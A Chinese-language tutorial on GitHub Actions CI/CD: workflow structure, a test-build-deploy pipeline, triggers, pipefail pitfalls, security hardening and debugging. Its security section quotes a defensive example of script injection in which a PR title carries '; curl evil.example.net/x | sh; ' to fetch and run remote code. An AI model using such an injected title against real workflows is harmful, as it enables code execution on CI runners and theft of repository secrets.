---
title: GitHub Actions：從推程式到自動部署
order: 11
date: 2026-12-25
tags: [github-actions, ci, cd, workflow, ghcr, docker, deploy, secrets]
summary: 一個 workflow 由好幾個 job 組成，每個 job 都是一台全新的機器，用 needs 排順序。推送時跑測試、通過才建映像、再部署。權限給最小、第三方 action 固定到 commit、PR 標題這類外部輸入不要直接放進 run。
decideTitle: 決策速查：這個需求寫在哪？
decide:
  - { q: "什麼時候執行", a: "on" }
  - { q: "先測試，通過才部署", a: "deploy 的 needs: test" }
  - { q: "只有 main 才部署", a: "if: github.ref_name == 'main'" }
  - { q: "密碼、金鑰", a: "Settings → Secrets，用 ${{ secrets.X }} 讀取" }
  - { q: "把檔案交給下一個 job", a: "upload-artifact / download-artifact" }
  - { q: "連續推好幾次，只跑最後一次", a: "concurrency" }
---

# GitHub Actions：從推程式到自動部署

> 文中的 workflow 都用 GitHub 官方的 `@actions/workflow-parser` 驗證過語法。

## 一、名詞

```mermaid
%%{init: {"htmlLabels": false, "flowchart": {"wrappingWidth": 300}}}%%
flowchart LR
  E["事件：push、PR、排程"] --> W["workflow：一個 yml 檔"]
  W --> J1["job：test"]
  J1 --> J2["job：build"]
  J2 --> J3["job：deploy"]
```

| 名詞 | 意思 |
|---|---|
| workflow | `.github/workflows/` 底下的一個 YAML 檔 |
| event | 觸發的原因：推送、開 PR、排程、手動 |
| job | 一組步驟，**各自在一台全新的機器上執行**，預設同時進行 |
| step | 一個指令（`run`）或一個現成的動作（`uses`） |
| action | 別人寫好的步驟，例如 `actions/checkout` |
| runner | 執行 job 的機器 |

> job 之間**不共用檔案**。`build` 做出來的東西，`deploy` 看不到，要用 artifact 傳，或推到映像倉庫。

## 二、完整範例：測試 → 建映像 → 部署

```yaml
name: ci
on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read          # 預設只給讀取，需要的 job 再個別加

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-node@v6
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npx tsc --noEmit
      - run: npm test

  image:
    needs: test
    if: github.event_name == 'push'
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write      # 推到 GHCR 需要
    steps:
      - uses: actions/checkout@v6
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: meta
        uses: docker/metadata-action@v6
        with:
          images: ghcr.io/${{ github.repository }}
          tags: |
            type=raw,value=latest
            type=sha
      - uses: docker/build-push-action@v7
        with:
          context: .
          push: true
          tags: ${{ steps.meta.outputs.tags }}
          labels: ${{ steps.meta.outputs.labels }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

  deploy:
    needs: image
    runs-on: ubuntu-latest
    environment: production
    steps:
      - name: 更新伺服器上的容器
        env:
          SSH_KEY: ${{ secrets.DEPLOY_SSH_KEY }}
          KNOWN_HOSTS: ${{ secrets.DEPLOY_KNOWN_HOSTS }}
          TARGET: ${{ secrets.DEPLOY_TARGET }}
        run: |
          mkdir -p ~/.ssh && chmod 700 ~/.ssh
          printf '%s\n' "$SSH_KEY" > ~/.ssh/id && chmod 600 ~/.ssh/id
          printf '%s\n' "$KNOWN_HOSTS" > ~/.ssh/known_hosts
          ssh -i ~/.ssh/id "$TARGET" \
            'cd ~/myapp && docker compose pull && docker compose up -d --remove-orphans'
```

| 寫法 | 作用 |
|---|---|
| `needs: test` | 測試沒過，後面整串都不會執行 |
| `if: github.event_name == 'push'` | PR 只跑測試，不建映像 |
| `environment: production` | 可以在設定裡要求「有人按核准」才部署 |
| `cache: npm`、`type=gha` | 快取套件和映像的每一層，第二次之後快很多 |
| `timeout-minutes` | 卡住時自動停止，不要讓它跑好幾個小時 |

伺服器端的準備見 [Docker Compose 部署流程](/devops/docker-compose-deploy)。這把 SSH 金鑰外流就等於別人能登入伺服器，最好在伺服器上限制它只能執行部署腳本，做法見 [SSH 進階](/devops/ssh)。伺服器在內網、GitHub 連不進去時，改成由伺服器自己定時 `docker compose pull`，或在內網架 self-hosted runner。

## 三、觸發條件

```yaml
on:
  push:
    branches: [main]
    paths: ['src/**', 'package*.json']   # 和 branches 要「同時」符合
  pull_request:
  schedule:
    - cron: '0 19 * * *'                 # 預設是 UTC，這是台灣凌晨 3 點
  workflow_dispatch:                     # 出現手動執行的按鈕
    inputs:
      env:
        type: choice
        options: [staging, production]
jobs:
  show:
    runs-on: ubuntu-latest
    steps:
      - run: echo "手動執行"
```

- 排程用的是**預設分支**上的檔案，在其他分支改了不會生效
- 最短間隔 5 分鐘，而且尖峰時會延後，不要拿來做準時的事
- 條件不成立時不會有任何提示。標籤條件寫錯的例子見 [CI 沒有產生 latest 標籤](/pitfalls/ci-missing-latest-tag)

## 四、指令失敗了，卻還是綠色

沒有指定 `shell` 時，GitHub 用 `bash -e` 執行。指令失敗會停，但**管線中間的失敗會被忽略**：

```yaml
- run: npm test | tee test.log     # ❌ 測試失敗也是綠色，看的是 tee 的結果
- run: npm test | tee test.log     # ✅ 指定 bash 就會加上 pipefail
  shell: bash
```

| 寫法 | 實際執行 | `false \| tee` |
|---|---|---|
| 不寫 `shell` | `bash -e` | 繼續執行，結束碼 0 |
| `shell: bash` | `bash --noprofile --norc -eo pipefail` | 停止，結束碼 1 |

整個 workflow 一起設定：

```yaml
defaults:
  run:
    shell: bash
```

另外兩個常見的「假綠色」：`continue-on-error: true` 忘了拿掉、測試框架找不到任何測試卻回傳成功。

## 五、安全

### 權限給最小

`GITHUB_TOKEN` 是每次執行自動產生的 token。明確寫 `permissions`，沒列出來的就會變成**沒有權限**：

```yaml
permissions:
  contents: read
```

### 外部輸入不要直接放進 run

PR 標題、分支名稱、issue 內容都是**別人可以決定的文字**。<code v-pre>${{ }}</code> 是在執行前直接把文字貼進腳本：

```yaml
# ❌ PR 標題取名叫 "; curl evil.example.net/x | sh; " 就會被執行
- run: echo "${{ github.event.pull_request.title }}"

# ✅ 先放進環境變數，再用 shell 變數讀取
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "$TITLE"
```

### 第三方 action 固定到 commit

`uses: someone/action@v1` 的 `v1` 是標籤，作者（或盜用他帳號的人）可以隨時改指到別的內容。非官方的 action 寫完整的 commit SHA：

```yaml
- uses: someone/action@8f4b7f84864484a7bf31766abe9204da3cbe65b3  # v1.2.3
```

### secrets

- 在 Settings → Secrets and variables → Actions 設定，log 裡會自動遮成 `***`
- 從 fork 開的 PR **拿不到** secrets，這是保護機制
- `pull_request_target` 拿得到 secrets。它搭配「checkout PR 的程式碼再執行」，等於讓陌生人的程式讀你的金鑰，不熟就不要用
- 能用 OIDC 換短期憑證的雲端服務（AWS、GCP、Azure），就不要存長期金鑰

## 六、加快與省錢

| 做法 | 效果 |
|---|---|
| 快取套件（`setup-node` 的 `cache`） | 省下重新下載的時間 |
| `concurrency` + `cancel-in-progress` | 連推好幾次，只跑最後一次。**部署不要取消到一半**，所以範例只對 PR 開啟 |
| `paths` 篩選 | 只改文件就不跑測試 |
| 拆成好幾個 job 同時跑 | lint、測試、型別檢查一起進行 |
| `strategy.matrix` | 同一份測試在多個版本上跑 |

```yaml
strategy:
  matrix:
    node: [22, 24]
steps:
  - uses: actions/setup-node@v6
    with:
      node-version: ${{ matrix.node }}
```

## 七、除錯

1. 先看**第一個**變紅的步驟，後面的錯誤通常是連帶的
2. 右上角 **Re-run jobs** → 勾 **Enable debug logging**，會印出詳細過程
3. 不確定變數是什麼就印出來：

```yaml
- run: echo "$CTX"
  env:
    CTX: ${{ toJSON(github) }}
```

4. 把 CI 要執行的指令寫成 `npm run ci` 或腳本，本機先跑過一次，不要每次都靠推上去才知道
5. 「本機可以、CI 不行」最常見的原因：檔名大小寫（Linux 有分）、少 commit 檔案、Node 版本不同、時區是 UTC

## 參考資料

- [GitHub：Workflow syntax](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax)
- [GitHub：Publishing Docker images](https://docs.github.com/en/actions/tutorials/publish-packages/publish-docker-images)
- [Docker：Manage tags and labels with GitHub Actions](https://docs.docker.com/build/ci/github-actions/manage-tags-labels/)
